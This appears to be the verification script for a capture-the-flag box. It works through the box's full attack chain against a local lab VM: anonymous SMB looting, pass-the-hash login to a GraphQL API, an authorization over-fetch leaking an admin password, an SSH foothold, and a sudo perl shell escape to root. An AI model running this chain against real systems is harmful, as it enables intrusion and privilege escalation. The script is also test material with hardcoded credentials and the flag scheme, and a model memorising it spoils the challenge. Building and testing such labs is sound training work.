#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, same
# as every other box in this series. Drives the REAL exploit chain --
# a genuine pass-the-hash GraphQL login with the raw NTLM hash string,
# then the GraphQL over-fetch bug, then a real SSH foothold and GTFOBins
# perl escape -- not a shortcut around any of it.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2221
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
BOADMIN_PASSWORD="Back0ffice-Recovery-9x!"
SVC_BACKOFFICE_NTLM_HASH="8846f7eaee8fb117ad06bdd830b7586c"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'domainzero-master-twosites:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

smb_get() {
    local share="$1" filename="$2"
    SSH "smbclient //localhost/${share} -N -c 'get ${filename} /tmp/smbget_out'" >/dev/null
    SSH "cat /tmp/smbget_out"
}

# Builds the JSON request body via Python's json.dumps rather than
# hand-escaping nested quotes in bash -- GraphQL query text is full of
# its own double quotes, and manually re-escaping them correctly for
# both bash AND JSON at once is exactly the kind of fragile nesting
# that silently broke an earlier box's own inline-quoted escape in
# this project. Callers below just write plain, unescaped GraphQL.
graphql() {
    local query="$1" token="${2:-}"
    local body
    body=$(python3 -c "import json, sys; print(json.dumps({'query': sys.argv[1]}))" "$query")
    if [ -n "$token" ]; then
        SSH "curl -s -X POST http://localhost:4000/graphql -H 'Content-Type: application/json' -H 'Authorization: Bearer ${token}' --data-binary @-" <<< "$body"
    else
        SSH "curl -s -X POST http://localhost:4000/graphql -H 'Content-Type: application/json' --data-binary @-" <<< "$body"
    fi
}

SSH "command -v smbclient >/dev/null 2>&1 || sudo apt-get install -y -qq smbclient >/dev/null 2>&1"
SSH "command -v curl >/dev/null 2>&1 || sudo apt-get install -y -qq curl >/dev/null 2>&1"

echo "== Flag 1-3: anonymous SMB recon on frontdesk =="
WELCOME=$(smb_get "reception" "welcome.txt")
F1=$(echo "$WELCOME" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 1 "$F1"
OPS_README=$(smb_get "ops-archive" "readme.txt")
F2=$(echo "$OPS_README" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"
echo "$OPS_README" | grep -q "backoffice" || { echo "ops-archive readme doesn't hint at backoffice" >&2; exit 1; }
PWDUMP=$(smb_get "ops-archive" "svc_backoffice_pwdump.bak")
F3=$(echo "$PWDUMP" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 3 "$F3"
echo "$PWDUMP" | grep -q "$SVC_BACKOFFICE_NTLM_HASH" || { echo "pwdump missing the expected NTLM hash" >&2; exit 1; }

echo "== Flag 4: GraphQL introspection against backoffice reveals the login mutation =="
INTROSPECTION=$(graphql 'query { __schema { queryType { fields { name } } mutationType { fields { name description args { name } } } } }')
F4=$(echo "$INTROSPECTION" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 4 "$F4"

echo "== Confirming the login gate actually gates (wrong credential denied) =="
DENIED=$(graphql 'mutation { login(username: "svc-backoffice", password: "definitely-wrong") { token } }')
echo "$DENIED" | grep -q "errors" || { echo "wrong credential was not denied" >&2; exit 1; }

echo "== Flag 5: PASS-THE-HASH -- login with the raw NTLM hash string, never cracked =="
LOGIN_RESULT=$(graphql "mutation { login(username: \"svc-backoffice\", password: \"${SVC_BACKOFFICE_NTLM_HASH}\") { token flag } }")
F5=$(echo "$LOGIN_RESULT" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 5 "$F5"
TOKEN=$(echo "$LOGIN_RESULT" | python3 -c "import json,sys; print(json.load(sys.stdin)['data']['login']['token'])")
[ -n "$TOKEN" ] || { echo "no token in login response: $LOGIN_RESULT" >&2; exit 1; }

echo "== Confirming an unauthenticated record query is denied =="
UNAUTHED=$(graphql 'query { record(id: 2) { id title internalNotes } }')
echo "$UNAUTHED" | grep -q "errors" || { echo "unauthenticated record query was not denied" >&2; exit 1; }

echo "== Flag 6: the GraphQL over-fetch bug -- svc-backoffice's own session over-fetches an admin-only record =="
RECORD=$(graphql 'query { record(id: 2) { id title internalNotes } }' "$TOKEN")
F6=$(echo "$RECORD" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 6 "$F6"
echo "$RECORD" | grep -q "boadmin" || { echo "over-fetched record missing the boadmin username hint" >&2; exit 1; }
echo "$RECORD" | grep -q "$BOADMIN_PASSWORD" || { echo "over-fetched record missing the boadmin password" >&2; exit 1; }

PUBLIC_RECORD=$(graphql 'query { record(id: 1) { id title internalNotes } }' "$TOKEN")
echo "$PUBLIC_RECORD" | grep -q "HLC{" && { echo "record 1 (role_required=None) unexpectedly contains a flag" >&2; exit 1; }
true

echo "== Flag 7: SSH foothold on backoffice (port 2222) as boadmin, using the leaked credential =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F7=$(SSH "sshpass -p '$BOADMIN_PASSWORD' ssh -p 2222 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null boadmin@localhost 'cat user.txt'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 7 "$F7"

SUDO_L=$(SSH "sshpass -p '$BOADMIN_PASSWORD' ssh -p 2222 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null boadmin@localhost 'sudo -l'")
echo "$SUDO_L" | grep -q "/usr/bin/perl" || { echo "sudo -l doesn't show the perl grant" >&2; exit 1; }

echo "== Flag 8-10: the real 'perl' GTFOBins escape (exec '/bin/sh'), as boadmin =="
# Written to a file over the OUTER ssh session's own stdin (the same
# safe pattern used for every other inline-code GTFOBins escape in this
# project) rather than inlined as a shell argument -- this already
# nests three levels of shell quoting (local -> outer provisioning SSH
# -> inner sshpass/ssh as boadmin on port 2222).
escalate_via_perl() {
    local shell_command="$1" outfile="/tmp/x_$$.pl"
    SSH "cat > $outfile" <<< "exec \"/bin/sh\", \"-c\", \"${shell_command}\";"
    SSH "sshpass -p '$BOADMIN_PASSWORD' ssh -p 2222 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null boadmin@localhost 'sudo perl $outfile'"
}
AUDIT_OUT=$(escalate_via_perl "cat /var/log/backoffice_audit.log")
F8=$(echo "$AUDIT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"

ROOT_OUT=$(escalate_via_perl "cat /root/checkpoint_notes.txt /root/root.txt; id")
echo "$ROOT_OUT" | grep -q "uid=0(root)" || { echo "perl GTFOBins escalation did not reach uid 0: $ROOT_OUT" >&2; exit 1; }
F9=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 1p)
check 9 "$F9"
F10=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 2p)
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
